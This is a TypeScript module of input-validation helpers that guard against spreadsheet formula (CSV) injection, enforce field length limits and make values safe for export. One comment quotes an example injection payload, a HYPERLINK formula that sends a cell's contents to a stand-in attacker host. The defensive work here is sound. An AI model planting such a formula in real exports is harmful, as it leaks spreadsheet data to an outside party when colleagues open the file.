// Shared (client + server) rules for free text typed into forms or imported from spreadsheets.

/** Characters that make Excel, Google Sheets and LibreOffice treat a cell as a formula (OWASP "CSV injection"). */
const FORMULA_START = /^[=+\-@\t\r]/;

export function formulaLike(s: string): boolean {
  return FORMULA_START.test(s);
}

/**
 * Account names and segment labels are refused when they start like a formula: a name such as
 * =HYPERLINK("http://evil.example/?"&A1) would otherwise run when a colleague opens an export.
 * Returns an error message, or null when the text is fine.
 */
export function formulaError(label: string, s: string): string | null {
  return formulaLike(s) ? `${label} cannot start with = + - @ or a tab (spreadsheet apps would run it as a formula)` : null;
}

/** Longest text accepted per field (H4). Names and short fields 200, e-mail 254, longer free text 2,000. */
export const TEXT_LIMITS = { name: 200, email: 254, segment: 60, long: 2000, options: 4000, recommendation: 500 } as const;
const FIELD_MAX: Record<string, number> = { email: TEXT_LIMITS.email, admin_email: TEXT_LIMITS.email, description: TEXT_LIMITS.long, options: TEXT_LIMITS.options };

const pretty = (k: string) => k.replace(/^_+|_id$/g, "").replace(/_/g, " ").replace(/^./, (c) => c.toUpperCase());

/** Error for the first text field over its limit, or null. Files (avatars) are checked by their own code. */
export function fieldLengthError(fd: FormData, overrides: Record<string, number> = {}): string | null {
  for (const [k, v] of fd.entries()) {
    if (typeof v !== "string" || k.startsWith("$ACTION")) continue;
    const max = overrides[k] ?? FIELD_MAX[k] ?? TEXT_LIMITS.name;
    if (v.length > max) return `${pretty(k)} is too long (${v.length.toLocaleString("en-US")} characters; the limit is ${max.toLocaleString("en-US")}).`;
  }
  return null;
}

/** Same check for one value (imports and JSON payloads). */
export function lengthError(label: string, v: unknown, max: number = TEXT_LIMITS.name): string | null {
  const s = v == null ? "" : String(v);
  return s.length > max ? `${label} is too long (${s.length.toLocaleString("en-US")} characters; the limit is ${max.toLocaleString("en-US")})` : null;
}

/** Excel refuses cells over 32,767 characters: shorten anything that long so an export can never fail. */
export const EXCEL_CELL_MAX = 32767;
export function excelSafe(v: unknown): unknown {
  return typeof v === "string" && v.length > EXCEL_CELL_MAX ? v.slice(0, EXCEL_CELL_MAX - 20) + " …(truncated)" : v;
}

/** One CSV cell: text that starts like a formula gets a leading apostrophe so spreadsheets show it as text. */
export function csvSafe(v: unknown): unknown {
  return typeof v === "string" && formulaLike(v) ? `'${v}` : v;
}

/** Key for spotting the same account twice in an import: case, outer spaces and repeated spaces ignored. */
export const dupKey = (name: unknown) => String(name ?? "").trim().replace(/\s+/g, " ").toLowerCase();